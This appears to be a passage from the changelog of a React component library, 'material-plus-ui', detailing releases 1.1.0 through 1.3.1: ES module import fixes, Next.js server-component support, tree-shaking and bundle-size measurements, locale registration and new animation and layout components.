The whole stylesheet goes from 109 kB to 113.5 kB — 15.6 kB to 16.2 kB gzipped — and the split sheets from 75 to 88. The point the split stops being the smaller download moves from about thirty components to about thirty-one, which `npm run build` measures rather than remembers.

The suite goes from 1281 tests to 1633 across sixteen new files, and the library from ninety-four components to a hundred and eleven.

## 1.3.1 (2026-08-29)

### Fixed

- **The package could not be imported by webpack, or by Node.** `package.json` says `"type": "module"`, which makes every `.js` in `dist/` a strict ES module — and a strict ES module has to name the file it imports. `tsconfig.json` compiles with `module: "Preserve"`, which emits each specifier exactly as the source wrote it, and the source writes them the way TypeScript's own `bundler` resolution reads them: `export * from './components/button'`, no extension. Bundling `MPButton` with webpack 5 produced **78 `Module not found` errors**, one for every specifier it reached, each of them the `fully specified` breaking-change notice — that is Next.js, Rspack and every Create React App descendant. `import('material-plus-ui')` in Node threw `ERR_MODULE_NOT_FOUND` on the first line of `dist/index.js`, which is any server-side render that does not go through a bundler first.

  It survived a release because Vite, esbuild and Rollup-with-`node-resolve` all guess the missing extension, and the documentation site, the test suite and 1.3.0's own measurements are Vite. `scripts/specify-imports.mjs` now rewrites the 884 specifiers in `dist/` — the `.d.ts` files too, which had the same problem for a consumer on `moduleResolution: node16` — and reads the output back afterwards rather than trusting itself, because what this guards against is not a build that crashes. It is a package that installs, type-checks and cannot be imported. webpack goes to zero errors, Node imports all 131 exports, and the three bundlers that already worked produce what they produced before.

- **The package broke a Next.js App Router build the moment a server component imported it.** Not a warning and not a runtime nuisance — the build stopped:

  ```
  Error: Failed to collect page data for /
  cause: TypeError: e.createContext is not a function
  ```

  from a `page.jsx` whose only line was `import { MPButton } from 'material-plus-ui'`. React ships two builds and the one a server component renders against has no `createContext`, no `useState`, no `useContext`, no `useRef` and no `useEffect`; a module that reaches for one has to say `"use client"`, and no module here said it. That is every App Router project, on the component a page starts as.

  `scripts/mark-client.mjs` now derives the set and writes it into `dist/`: **76 of the 200 modules**, which is every module that renders. It runs after `terser`, because `terser` deletes the directive — `compress.directives` is on by default and reads `"use client"` as a redundant prologue.

  Two things it deliberately does not mark. The **barrels**: `dist/index.js` re-exports the whole library, and a directive there would make one import of `MPBox` pull all of it across the boundary — a re-export of a client module from a server one is exactly what a boundary is, and every bundler follows it. And the **data**: `internal/i18n.ts`, the nine message tables and the eighteen locales, so `registerMPMessages` can be called from wherever an application does its setup.

  Verified rather than reasoned: twenty-eight pages, one per component and every one of them a server component, now prerender through a real `next build`. The directive costs nothing — a bundler removes it, and the gzipped figures below are the same to the byte with it and without.

### Changed

- **English is nine modules instead of one object, and a component carries the namespace it speaks.** 1.3.0 moved the eighteen translations out of the library so that a component saying one word did not hold every word in every language. English stayed, as one `MPMessages` object with a namespace per component in it — and one object is indivisible. A bundler can drop a module nobody imports and an export nobody reads; it cannot drop a _property_. So `MPButton`, which says _Loading_, went on shipping the calendar's eighteen strings, the pager's seven and the chat bubble's six: **1.75 kB of table for the 130 bytes of it that got rendered.**

  The strings are `src/internal/messages/`, one module per namespace, and `resolveMessages(locale)[namespace]` is now `resolveNamespace(namespace, locale)` — handed the English table rather than looking it up, which is the whole of why the other eight can be left out. A call site reads `useMPMessages(COMMON, locale)`, and the namespace object carries its own name so it cannot say one namespace while passing another's words. All of this is internal: `registerMPMessages`, `MPLocale`, `MPPartialMessages`, `MPLocaleProvider`, every `labels` prop and every registered translation behave exactly as they did, and the merge is still a namespace at a time so a partial language still falls back to English one namespace at a time.

- **The icons are two modules now, and that is what makes `ICONS` work in a server component.** A component handed to a client component _as a prop_ has to be a client reference — otherwise `<MPIcon icon={CheckIcon} />` in a server component fails with _Functions cannot be passed directly to Client Components_, pointing at a `forwardRef` object, because `lucide-react` marks its `Icon` module and not its icons. But `ICONS` is read with a property access, and a server component cannot read a property off a _client_ module's namespace either: it gets `undefined` and React reports an invalid element type. Whichever way the single file was marked, one of its two halves broke.

  So `constants/glyphs.ts` is the twenty-nine renamed lucide exports and carries the directive, and `constants/icons.ts` re-exports them and holds the table without one — a plain server-side object whose values are client references. `material-plus-ui/constants/icons` is still the path, the named exports are still what the components import, and both halves now work from a server component. Bundles are unchanged: `MPButton` is the same 23 modules and the same 2.9 kB, because `ICONS` is still an export nobody reads.

- **The build marks a class list pure as well as a `forwardRef`.** A long list of Tailwind utilities is written here as an array of lines joined with a space, which is a readable way to spell a hundred characters and — to a bundler — a method call on an array. `['a', 'b'].join(' ')` cannot be proved harmless any more than `forwardRef(fn)` can, so every such constant in a module was kept the moment anything in that module was imported. `internal/surface.ts` is where it showed: `MPBox` renders a `<div>` and reads one export from it, and was carrying `FADE` and `SHEET_MOTION` — the motion classes for the portalled surfaces, which an `MPBox` has none of — for 60% of its bundle. `scripts/annotate-pure.mjs` annotates the 24 of them, finding the array by matching brackets rather than by a pattern, since `[&>svg]:size-full` inside a string would end a naive one in the wrong place. It refuses to annotate an array with a call in it, so the day one has a side effect it is not quietly marked away.

### Added

- **`npm run measure`, and the build runs it.** `scripts/measure-bundle.mjs` bundles `dist/` with esbuild for six fixed scenarios and prints the gzipped size of each, the way `build-split-styles.mjs` already prints where the split stylesheet stops paying. The reason it is a bundler and not `unpackedSize` is 1.3.0: a package with no `sideEffects` field shipped a 62.3 kB bundle for an `MPBox`, and nothing about the published files said so. It also checks that `material-plus-ui/components/button` still costs what the barrel costs — the subpath exports are documented as insurance rather than as a recommendation, and that is only true while the two are the same.

### The measurements

esbuild, gzip, React and `@base-ui/react` external — this library's own contribution, measured on the same harness before and after. Rollup and webpack 5 were run beside it and agree within a few hundred bytes; webpack could not be run against 1.3.0 at all, which is the first entry above.

| Scenario        | 1.3.0   | 1.3.1   |
| --------------- | ------- | ------- |
| `MPBox`         | 0.5 kB  | 0.4 kB  |
| `MPButton`      | 3.4 kB  | 2.9 kB  |
| `MPTextField`   | 4.6 kB  | 4.1 kB  |
| `MPDatePicker`  | 10.0 kB | 9.6 kB  |
| Five components | 7.8 kB  | 7.3 kB  |
| Ten components  | 11.5 kB | 11.1 kB |
| Everything      | 64.2 kB | 64.1 kB |

The last row barely moves, and that is the shape of the whole release: nothing was removed, so a project using all of it pays what it paid. What changed is the floor — what a project pays before it has used anything in particular.

### What a server component still cannot do

Two things, and both of them are React's rules rather than this library's. **Hooks** — `useMPSnackbar`, `useMPLocale` — only run in a client component; the providers they belong to render from a server layout perfectly well. And **a callback cannot cross the boundary**: `<MPButton onClick={…} />` needs `"use client"` on the file that writes it, exactly as a bare `<input onChange>` does.

Consumers on a bare Rollup build will see `MODULE_LEVEL_DIRECTIVE` warnings, one per marked module. Every library that supports React Server Components produces them, and `onwarn` filters them. Vite, esbuild, webpack and Next.js emit nothing — checked, not assumed.

### Measured and left alone

- **The six motion tables in `internal/animate.ts`.** `ANIMATION_CLASS`, `DURATION_TOKEN` and `EASING_TOKEN` are keyed by effect, so an `MPAnimateFade` carries all six effects' rows and reads one. Split per effect it is 1.39 kB against 1.29 kB — 102 bytes, on seven components and on nothing else. The three tables are the one place the specification's reasoning is legible as a set: _five of the six decelerate_, _`grow` and `zoom` share a keyframe_. That reasoning is worth more than the hundred bytes.
- **`lucide-react`'s shared runtime**, which is 1.44 kB on every bundle that draws a glyph — `Icon`, `createLucideIcon`, the context and five case-conversion helpers, for an `MPButton` that draws one spinner. Vendoring the twenty-nine glyphs this library uses would take `MPButton` to 2.2 kB and remove the only runtime dependency there is. It would also mean shipping somebody else's artwork under their notice, and this library's position is that it draws no icons of its own.

## 1.3.0 (2026-08-27)

### Changed

- **The package now says `sideEffects`, and that one line is most of this release.** Without the field a bundler has to assume every module in a package might do something on import, so a barrel of `export *` — which is what `src/index.ts` is — pulls all 172 of them in and keeps whatever it cannot prove inert. Measured with esbuild and with Rollup, against React and `@base-ui/react` as externals: importing `MPBox`, which renders a `<div>` with three classes on it, produced a **203-module, 62.3 kB gzipped** bundle. So did importing `MPButton`. So did importing five components, and ten. Using one component out of ninety-four cost 86% of using all of them, which is another way of saying the library was not tree-shakeable at all and had been telling people it was. It is `["**/*.css"]` rather than `false`, because a bare `false` is what lets a bundler drop `import 'material-plus-ui/styles.css'` on the grounds that nothing reads its exports.
- **The build marks every `React.forwardRef` and `React.createContext` call pure** — 86 of them — and `terser.config.json` keeps the annotations rather than consuming them. `sideEffects` lets a bundler drop a whole module; this is what lets it drop one export from a module that has several. Nine files hold more than one component, and `MPTab` on its own went from 4.48 kB to 2.19 kB. It is `scripts/annotate-pure.mjs` over the emitted JavaScript rather than a comment in the source, because the annotation sits in the middle of a declaration line that is already 87 columns against a limit of 100 — written in `src/`, Prettier's answer to the overflow re-indents thirty component bodies, which is four thousand lines of diff and the blame history of every file it touches in exchange for a comment that says the same thing sixty-eight times. The script counts what it annotated against what the source declares and fails the build if the two disagree.
- **`resolveMessages` reads a registry instead of a built-in table, and the eighteen translations moved to `src/locales/`.** This is the breaking change. A component that says a single word — `MPButton` says _Loading_ — held a static import chain down to every string in every language, and a bundler cannot drop data that something imports: 32 kB of the 38 kB an `MPButton` bundle weighed was Thai, Hindi and sixteen others. The tables are modules now and nothing in the library imports them, so an application hands over the ones it speaks:

  ```ts
  import { registerMPMessages } from 'material-plus-ui';
  import { ko } from 'material-plus-ui/locales';

  registerMPMessages(ko);
  ```

  After that call `locale="ko"` resolves exactly as it did before, on a provider or on a component, because it is the same table. `registerMPMessages(...LOCALES)` restores the old behaviour in one line and costs exactly what the old behaviour cost. A tag nobody registered falls back to English the way an unsupported tag always has, so the failure mode of forgetting the line is English words and never a broken render — and `MPLocale` is a plain object, so a language this library does not ship is now a supported case rather than eighteen `labels` props.

### Added

- **`material-plus-ui/locales`, and `material-plus-ui/locales/<tag>` for one language at a time.** Named exports under their tags, hyphenated ones camel-cased (`zhHans`, `zhHant`), plus `LOCALES` for all eighteen as an array. English is about a kilobyte and each language after it about six hundred bytes gzipped.
- **`registerMPMessages`, `MPLocale` and `MPPartialMessages` are public.** The first is the whole of the new API; the other two are what you write a table of your own against. `aliases` on an `MPLocale` is how one table answers to several tags — it is what `zh-hant` uses for `zh-TW`, `zh-HK` and `zh-MO`, and it replaces the alias map that used to live in `internal/i18n.ts`.
- **`material-plus-ui/components/<name>` reaches a component without going through the barrel.** `import { MPButton } from 'material-plus-ui/components/button'` and the root import now produce byte-identical bundles, so this is insurance rather than a recommendation: a bundler that gets tree-shaking wrong, or a build that does not read `sideEffects`, has a path that cannot go wrong.
- **`material-plus-ui/styles/tokens.css` and a sheet per component.** `dist/styles.css` is unchanged and is still the right answer for most projects, but it is 109 kB whether a page renders one component or all of them, because Tailwind generates from a file scan and not from an import graph. The same rules are now also cut along the seams the components are: the tokens once, and `material-plus-ui/styles/button.css` beside it. One component is 3.8 kB gzipped against 15.6 kB for the whole sheet, five is 5.5 kB, ten is 8.0 kB. The sheets repeat each other's utilities, so the total climbs faster than the whole sheet's does and passes it at around thirty components — `npm run build` measures where that crossing is and prints it, so the figure in the docs cannot quietly stop being true.
- **`scripts/build-split-styles.mjs`, which fails the build rather than trusting itself.** A component's sheet is decided from its own import graph and from which `mp-` class names its files spell, both read out of the source. Two things are then checked: that every selector a scan of all the sources produces exists in some split sheet, and that no sheet reads a custom property neither it nor `tokens.css` defines. Both failures would otherwise be invisible — the component renders, the page is merely wrong — and neither can survive a build now.

### Notes on the measurements

Every figure above is gzip, from a real bundler over a real install, with React external. The marginal column is what this library costs on top of `@base-ui/react`; the total column adds Base UI in.

| Scenario        | Before  | After   | Before, with Base UI | After, with Base UI |
| --------------- | ------- | ------- | -------------------- | ------------------- |
| `MPBox`         | 62.3 kB | 0.5 kB  | 153.2 kB             | 2.3 kB              |
| `MPButton`      | 62.3 kB | 3.4 kB  | 153.3 kB             | 6.2 kB              |
| Five components | 63.1 kB | 7.4 kB  | 154.1 kB             | 33.6 kB             |
| Ten components  | 64.0 kB | 11.8 kB | 161.6 kB             | 81.1 kB             |
| All ninety-four | 72.4 kB | 64.3 kB | 202.1 kB             | 193.6 kB            |

The last row is the one that did not move much, and that is the point: nothing was removed. What changed is that the bill is now itemised.

## 1.2.0 (2026-08-23)

A pass over every component asking one question: when this thing changes, does it _change_, or does it cut? Fourteen places cut. The list below is what each of them does now, and the reasoning where the answer was not simply "add a transition".

### Fixed

- **`MPSelect`'s popup appeared with no animation at all.** Every other portalled surface in the library — the menu, the popover, the combobox's list, the dialog, the drawer, the overlay, the snackbar, the colour picker's panel — wears `FADE` from `internal/surface.ts`. The select's list was written with a positioner class of its own and never picked it up, so a control that is otherwise `MPTextField`'s shell wearing a chevron snapped its list onto the page while the field around it eased. Its positioner also takes `PORTAL_LAYER` now, which is the same three utilities plus the `mp-portal` hook every other portalled element carries for a host to hang its own reset off.
- **The keyboard cursor was invisible on the chosen row of `MPSelect` and `MPCombobox`.** Both wrote it as `data-highlighted:bg-mp-on-surface/8` straight on the row, where `MPMenu` — the same object with the same rows — puts an `MPStateLayer` under it. A background can only be replaced, and a chosen row already has one, so the highlight and `data-selected:bg-mp-secondary-container` were two `background-color` utilities of equal specificity with the winner decided by the order Tailwind sorted them in. The selected fill won: the list gave the arrow keys nothing to follow on the row it opens on. A layer composites instead — and, unlike a background, fades.
- **`MPSwitch`'s and `MPSegmentedButton`'s glyphs swapped with `display`, which cannot be animated at all.** The switch thumb travels its groove and changes size over 200ms and the glyph riding in it cut from a cross to a tick partway through; a segment's container and ink cross to the selected treatment over the same 200ms and the tick was stamped on top of that. Both pairs cross-fade on `opacity` now, stacked rather than laid out side by side, because for the length of a fade both are drawn. It also retires the hazard the old wrappers existed for: `hidden` and `MPIcon`'s own `inline-flex` are both display utilities, so which won came down to stylesheet order.
- **`MPColorPicker`'s tick jumped between swatches and its hover elevation had nothing to arrive on.** Choosing a swatch does not change the swatch, so the mark moving _is_ the feedback, and a mark that arrived in one frame read as a flicker. It is drawn on every swatch now and transparent on all but one — the only arrangement it can fade from, since a mark that is not in the DOM has nothing to travel out of.

### Changed

- **The checkbox's mark and the radio's dot grow in.** Both containers already eased and the half of the control that says what the answer _is_ was the half that snapped. They start from different places, and the difference is what each of them is: a tick is a stroke, and from zero it spends its first frames as a smudge too small to read as a tick, so it starts at 60%; a disc at any size is still a disc, so the dot grows out of the middle of the ring the way MD3 draws it. Base UI holds each indicator mounted until its transition finishes, which is what gives them an exit as well as an entrance.
- **A modal `MPDrawer` comes in from the edge it is attached to, and `MPDialog` grows as it fades.** These are the two surfaces that take the whole page, and they now share `SHEET_MOTION`: `medium4` on `emphasized-decelerate` arriving, `short4` on `emphasized-accelerate` leaving, which is MD3's own pair. The rule the other floating surfaces follow — a box full of text should not travel — is about opening _at_ something the reader is aiming for, and neither of these does. A drawer arrives at an edge, which is the one part of the window nobody is reading; a dialog arrives at nothing. What a bare fade cost them was direction: a left drawer and a right one were the same event, and a dialog that faded was indistinguishable from a dialog that had always been there. The dialog grows from 95% rather than the specification's 80%, because growing is the one transition here that resamples text and 80% of a 560dp sheet starts it 56px narrower than it ends. A full-screen dialog has no middle to grow out of and only fades.
- **`MPSnackbar` comes in from the edge its stack is pinned to.** The same argument, and the position is a fact the component already knew and was not saying while it mattered. One duration in both directions rather than the sheets' asymmetric pair: a snackbar often arrives behind two others, and an entrance long enough to read as an arrival makes a queue of three feel like it is buffering. The travel is `translate` rather than `transform`, because Base UI writes a swiped plate's offset onto the inline `transform` and a travel spelled the same way would be wiped out by the first flick.
- **`MPBottomNavigation`'s active indicator widens out of a circle** instead of one fill switching off as another switches on. The slot the glyph sits in cannot be the thing that grows — it is what holds the destination in place, and a row of five would shuffle sideways every time the reader moved between them — so the fill is a layer inside it, travelling between the slot's full width and a circle exactly as wide as the slot is tall. `width` rather than `scale-x`, because a `corner-full` circle stretched horizontally is an ellipse where one that widens is a pill at every frame.
- **An arriving `MPTabPanel` fades in.** The indicator slid under the labels and the content it points at cut, so the bar animated its own decoration and snapped the thing the decoration is for. There is no matching fade out, and that is structural: Base UI keeps a leaving panel in the layout until its transition finishes, so an exit would put both panels in the flow and grow the page to hold the pair before collapsing onto the new one.
- **`MPFloatingActionButton` travels between its two widths.** `extended` is a prop callers change, most often on a scroll, and MD3 draws the disc _becoming_ a stadium. There is no interpolating a definite width towards `auto`, so the distance is split: the button raises its own `min-width`, padding and gap, and the label's track is a single grid column travelling between `0fr` and `1fr` — which resolves to exactly the width the label needs at one end and to nothing at the other, rather than to a `max-width` guess large enough for the longest label anyone might pass. The label therefore stays in the DOM while the button is a disc, clipped to nothing; `aria-label` names the button either way, so nothing is announced twice.
- **`MPSlider`'s handle travels to a value it was not dragged to.** A slider moves in two ways and only one of them wants a transition: an arrow key or a click on the track is a jump, and a drag is the handle being held. Both parts travel on `short2` and both switch the transition off while the control is being dragged, or the handle would trail the pointer by its own duration.
- **`MPBadge` grows in and shrinks back out.** A count that simply appeared is a count nobody saw change, which is the whole event a badge exists to report. `visibility` stays as what hides it, joined by the scale rather than replaced by it: a badge parked at `opacity: 0` is still visible to find-on-page, and `visibility` happens to interpolate in exactly the shape this needs — visible from the first frame on the way in, visible until the last on the way out. That is what lets an `invisible` badge keep its count in the DOM, and it has to, because an element with nothing inside it has no size to shrink from.
- **Stepping a month turns the calendar's page.** A grid that swapped in place said which month it was in the header and nothing about which way the reader had gone, on a control whose whole job is moving between them. A keyframe rather than a transition, because what changed is the _content_ of six rows and there are no two states to interpolate; restarted by clearing `animation-name` rather than by keying the rows, because a `key` would unmount the cell a reader's focus is standing on in the middle of an arrow-key walk across a month boundary. Only the weeks turn — the weekday names above them are the same seven whatever month it is — so the header row and the weeks are separate `rowgroup`s now, which is the arrangement a table has anyway.
- **The reduced-motion answer is a decision per component, as it is for the `MPAnimate*` effects.** Where a travel would be the only thing lost, it is simply not declared — the drawer, the dialog and the snackbar ask for it with `motion-safe:` rather than negating it with `motion-reduce:`, which also avoids four pairs of classes of equal specificity settling their argument by stylesheet order. What is left in each case is exactly the fade those surfaces had before. The calendar's page turn is switched off in the same unlayered block the loading indicators use, leaving the swap. Controls that resize in place — a tick growing inside an 18dp box, a navigation pill widening, a FAB extending — are left alone, which is the line the switch thumb and the tab indicator already drew.

### Added

- **`--mp-sys-motion-duration-short2`, at MD3's own 100ms.** The first duration token here shorter than 200ms, added under the rule the token block states — the ones something in the library actually reads. Its one reader is an `MPSlider` handle catching up with a value the keyboard moved: an arrow key held down repeats faster than 200ms, so a handle on `short4` would never finish one step before the next began.

## 1.1.0 (2026-08-16)

### Fixed

- **A refused pointer capture took `MPPanes` down with it, and took the page's text selection with it.** `beginDrag` captured the pointer before anything else, and `setPointerCapture` throws `NotFoundError` for an id that is not an active pointer — which is reachable whenever the press is over before React's handler runs, and is what a synthesised `pointerdown` produces in Firefox every time. The exception abandoned the rest of the function: no `data-dragging`, no move listeners, and `document.body` left `user-select: none` with no drag on screen to explain why and no `end` coming to hand it back. The capture is attempted and allowed to fail now. It is genuinely load-bearing — the listeners are on the handle, so without it a boundary stops following a pointer that has moved off it — but a drag that only works over the handle is a smaller problem than a page nobody can select.

### Added

- **Eleven motion components: `MPAnimateFade`, `MPAnimateGrow`, `MPAnimateZoom`, `MPAnimateSlide`, `MPAnimateRotate`, `MPAnimateBlink`, `MPAnimateAppear`, `MPAnimateLighting`, `MPAnimateMarquee`, `MPAnimateHeadline` and `MPAnimateTyping`.** Every one of them is a wrapper around content that was already going to be there, and every duration and curve it does not take is a Material motion token rather than a number — `medium2` for an arrival, `short4` for an exit, `long2` for half a turn, the emphasized set for anything entering or leaving a screen. They share one set of props (`duration`, `delay`, `easing`, `repeat`, `alternate`, `paused`, and a `trigger` of `mount` / `visible` / `hover` / `manual`), so learning one is learning all eleven.
- **The machinery is `internal/animate.ts` and one `@keyframes` per effect in `src/styles.css`, and it generates no CSS.** Each effect runs from a from-state written entirely in `--_mp-anim-*` custom properties to the element's natural one; the module fills slots and the stylesheet decides what they mean. That is the split `accentSlots()` already makes for colour, forced by the same constraint — Tailwind only ever sees class names that appear literally in the source, so a class per duration would not survive the first prop. A duration nobody sets resolves to `var(--mp-sys-motion-duration-medium4)` rather than to `400ms`, because only one of those two moves when a page retunes its motion tokens.
- **`mode="out"` is free, and correct.** Because the from-state is in the keyframe rather than in a second class, running an effect backwards is `animation-direction: reverse` and nothing else — so all five of the effects that take a `mode` get an exit without a second rule. CSS mirrors the timing function along with the frames, which means an entrance eased on `emphasized-decelerate` comes back accelerating: exactly the pair MD3 asks for, supplied by the browser. `fill-mode: both` throughout, so a faded-out element stays out instead of snapping back the moment the animation ends, and an untriggered one sits paused on its own first frame without a second class to describe waiting.
- **`MPAnimateAppear` writes the animation onto the children themselves, never onto wrappers.** That is the whole design constraint rather than an implementation detail: a component that wrapped each child would break every layout that cares what its children are — flex and grid, `<ul>`/`<li>`, a table, a primitive that walks its own children — and would break them silently, the moment somebody added an animation to a list that had been fine. Only a bare string has no element to write onto, and that one gets a `<span>`. The stagger is per child, which makes grouping the way to opt part of a list out, and the travel is `0.75rem` — a settling rather than an entrance, because a long travel repeated down eight rows turns the block into something moving and leaves a reader chasing the row they wanted.
- **The four continuous effects each solve the problem that stops them being a keyframe and a number.** `MPAnimateLighting` animates a conic gradient's `from` angle — only animatable because the angle is a registered custom property with a type — rather than rotating the pseudo-element, since a rectangle spun about its centre is wider than the rectangle and swings its corners out on every quarter turn; the light sits at `z-index: -1` in an isolated stacking context so it reads as a glow escaping from under the edges rather than a border drawn around them. `MPAnimateMarquee` lays the content down twice and travels each copy its own length plus the gap, so there is no seam and nothing is measured — a percentage `translate` resolves against the element's own box. `MPAnimateHeadline` puts every line in the same grid cell and hides the ones not showing with `visibility` rather than `display`, so the reel is as large as its longest line from the first frame and never resizes the page under itself. `MPAnimateTyping` advances by grapheme rather than by code point, because `👩‍👩‍👧` is seven code points and a `한` typed on a Korean keyboard can be three.
- **A marquee takes a speed, not a duration.** A duration would put a strip of four logos and a strip of forty across the same box in the same time, with the long one arriving as a blur; pixels per second moves both at the pace of a reader. The strip is re-measured through a `ResizeObserver`, and the gap is read back off the computed style rather than parsed from the prop, since `'2rem'` is only a number once a font size has been resolved. `pauseOnHover` is on by default and is not decoration: content moving past a pointer cannot be clicked, and a link inside a marquee that never stops is a link nobody can follow.
- **Every effect answers `prefers-reduced-motion`, and each answer is a decision rather than "off".** The CSS ones are switched off wholesale in the stylesheet; the two written in JavaScript read the query through `useSyncExternalStore`, because a media query is an external store and reading it in an effect would start a typewriter for one render in front of a reader who asked not to see it. Where stopping would destroy the message the effect stops in a state that still carries it: a lighting arc becomes an even glow that still marks the live row, a marquee holds still because a row of logos that has stopped is still a row of logos, and a typewriter simply shows its text, caret included.
- **`MPAnimateBlink` is documented with the argument against it.** It is the one kind of motion this library otherwise refuses — a reduced-motion reader sees none of it, and `min={0}` makes the element genuinely absent for half of every cycle — so the docs say plainly that the pulse must never be the only thing carrying the message. Its cycle is symmetric (full, faint, full) so that however many times it runs it ends where it started; a keyframe that stopped at faint would leave the element permanently half drawn, which reads as a rendering fault rather than as an effect that has finished. It is also the only effect whose `repeat` defaults to `infinite`, because a single blink is a flicker and nobody asks for a flicker.
- **Two of them exist because a rotation and a zoom are each two gestures, and one of them is deliberately not built.** `MPAnimateRotate` takes `from` and `to`, so one component covers both an arrival that swings into place and an endless spin that starts where it ends — a second component for the second case would be the same keyframe under another name. `MPAnimateZoom` and `MPAnimateGrow` share one keyframe for the same reason, and differ only in distance and anchor: `0.4` about the centre against `0.8` about wherever a caller points. `MPAnimateZoom` has no `origin` on purpose, and writes the centre onto the element rather than leaving it to the stylesheet, because a zoom anchored to a corner _is_ a grow and an inherited `transform-origin` should not be able to quietly turn one into the other. What is not here is MD3's container transform: the specification's version morphs one element's bounds into another's, which needs both elements and a shared identity between them, and a wrapper can only honestly offer the half one component can do alone.
- **A Motion group in the docs and the gallery, and the shared `MPAnimateProps` rows in the props table.** Added with the first of the eleven and joined by the ten after it.
- **Seven components: `MPGrid`, `MPGridItem`, `MPContainer`, `MPTabs`, `MPFloatingActionButton`, `MPBottomNavigation` and `MPPagination`, plus `MPRating`.** Where MD3 defines the component the specification is followed to the number — a primary tab is 48dp with a rounded 3dp indicator under its label and 64dp once a glyph sits above it, a floating button is 56dp at `corner-large` under `primary-container`, a navigation bar is an 80dp `surface-container` with a 64×32dp `secondary-container` pill behind the glyph of the destination you are on, a container's margin is the specification's 16dp — and where it does not, the component is built out of the specification's own roles and this library's own ladders rather than out of sizes invented for it. This is the layout half of the library arriving at once: until now there was a sheet (`MPBox`) and a splitter (`MPPanes`) and nothing that answered "how wide is the page" or "how does the content divide itself up".
- **The grid changes at Material's window size classes, not at Tailwind's breakpoints.** `span`, `offset`, `columns` and the gutters all take either a value or a map keyed by `compact` / `medium` / `expanded` / `large` / `extra-large` — 0, 600, 840, 1200 and 1600dp, which is the axis MD3's layout grid is actually described along. Tailwind changes at 640/768/1024/1280, which is a different set of numbers for the same idea, and a grid reflowing at one set while the `md:` utility beside it reflows at the other is a layout that is subtly wrong at exactly one width and impossible to reason about at every other. Given two ladders the library takes the specification's, and documents how to line the other one up with it.
- **The column arithmetic is real CSS in `src/styles.css`, driven by inline `--_mp-*` slots.** A column is `(100% + gutter) * span / columns - gutter`, recomputed at four widths, on an element whose column count is declared on its **parent** — none of which Tailwind can spell, because it finds classes by scanning source text and `columns` is a number a caller picks at runtime. So the count and the two gutters are declared on the grid and _inherited_ by the items rather than passed through a React context, which is not a shortcut: a media query can change an inherited custom property without React hearing about it, so the count an item lays itself out against is always the one that is on screen. A context would have to re-render the subtree at every window class to say the same thing. Every slot cascades upward, so a `span` naming only `expanded` writes one custom property and not five.
- **`MPTabs` is MD3's `primary` and `secondary`, and there is no third.** They are not two levels of emphasis, they are two depths — primary tabs are the top level of a screen, secondary tabs divide the content inside one of its panels — and the specification separates them three ways, all of which are here: a 3dp rounded indicator under the label against a 2dp square one across the whole tab, the accent on the chosen label against the plain ink, and the glyph above the label against before it. A `variant` ladder like the buttons' would be an emphasis axis, and a tab bar has nothing to be emphatic about: it is the map of a screen, not an action on it. The indicator insets itself by exactly the tab's own inline padding, carried as one declaration on the root so the two cannot disagree.
- **There is no `orientation` on the tabs, and the omission is the specification's.** MD3 has no vertical tabs: a column of destinations down the side of a screen is a **navigation rail**, which is a different component with different behaviour — it switches what the _screen_ is rather than which panel of one is showing, and it is not one tab stop with arrow keys inside it. A tab bar turned on its side would claim the tab contract while looking like the other thing.
- **No speed dial on the floating button.** A FAB that fans out into three or four smaller ones is a Material **2** pattern and MD3 dropped it: the actions are unlabelled discs in the corner of the screen, they cover the content the reader was looking at, and a fan of buttons claiming `role="menu"` without the keyboard contract of one is worse for a keyboard reader than something that never claimed anything. Several actions behind one press belong in an `MPMenu` — which _is_ a menu, with the roving focus, the typeahead and the escape behaviour that word promises — opened from this button.
- **The floating button is the one component in the library whose corner rides the size ladder**, and it is on it because the specification puts it there: `corner-medium` on the 40dp small button, `corner-large` on the 56dp one, `corner-extra-large` on the 96dp large one. Everywhere else a radius is a statement about what kind of object something is rather than a size to taste and stays fixed across the rungs; here the _object_ changes with the rung, which is MD3's own reading of it — a 96dp disc and a 40dp one are two different pieces of furniture, not one at two sizes.
- **`MPBottomNavigation` is a `<nav>` of ordinary buttons and links, not a tab list.** A tab list owes a keyboard reader one tab stop for the whole set and arrow keys within it, and owes a screen reader a panel per tab; a navigation bar changes what the **page** is. Claiming the role without the behaviour is worse than never claiming it, because a reader will reach for arrow keys that do nothing. What is claimed instead is `aria-current="page"`, which is the honest statement. Its `labels` prop drops names from the pixels and never from the document — a glyph on its own has no accessible name at all. MD3 calls this the navigation bar; the export keeps the name the pattern is still known by, and the docs say so.
- **Neither the navigation bar nor the segmented button takes a `color`.** The active indicator is `secondary-container` because the specification says it is, and for the reason that component already gave: a mark saying _where you are_ is not an accent statement, and `primary` is what a screen reserves for the action it is about. A navigation bar does nothing.
- **`MPPagination` and `MPRating` are not in the specification, and are built out of it anyway.** What is Material about the pagination is everything around the decision — cells on the library's control-height ladder, the current page filled with the accent under its own ink, the state layer MD3 uses in place of a hover colour — and the row is pinned to a constant number of slots so that stepping from page 1 to page 2 does not relayout it under the pointer that just pressed one. A gap of exactly one page is filled with that page rather than with an ellipsis wider than the number it replaced. `getPageHref` turns the numbers into real links so a crawler can follow them, while `onPageChange` still cancels the navigation for a client-side router; the page being read and a spent stepper stay buttons, because neither is somewhere to go and `disabled` is not something an `<a>` can be.
- **The rating is a radio group of real inputs, one per choosable score.** A rating _is_ "exactly one of these", so the browser hands over everything a row of `<button>`s would have to reimplement: one tab stop for the set, the arrow keys within it, `aria-checked`, a value in a form submission and `required` validation. Each input is visually hidden under the half of a star it stands for, so a pointer presses a star and a keyboard presses a radio. `precision` bounds what can be _chosen_ and nothing else — a `4.3` is drawn as four stars and a third at every setting, because an average is not a choice and rounding it would be reporting a different number from the one the component was handed. The fraction is a clip over the star beside it rather than a transform, so nothing is scaled and it fills from the right under RTL with nothing being told to.
- **`readOnly` on the rating is the one in this library that does not drain the saturation.** It is not a control being held still: there are no inputs left at all, only a `role="img"` carrying the score as a sentence — twenty focusable radios on a page that was only reporting a number is twenty tab stops nobody asked for — and a row of grey stars would say the score itself was unavailable. `disabled` is the other thing and does drain it, exactly as on every other control.
- **The stars are not amber, and cannot be.** MD3 defines four accent families and a fifth colour hardcoded here would be one the token sheet has no name for, a theme has no way to change, and a page could not restyle — the only such colour in the library. A product whose stars must be gold sets `--mp-sys-color-tertiary` and asks for `color="tertiary"`, which is the answer this library gives everywhere else.
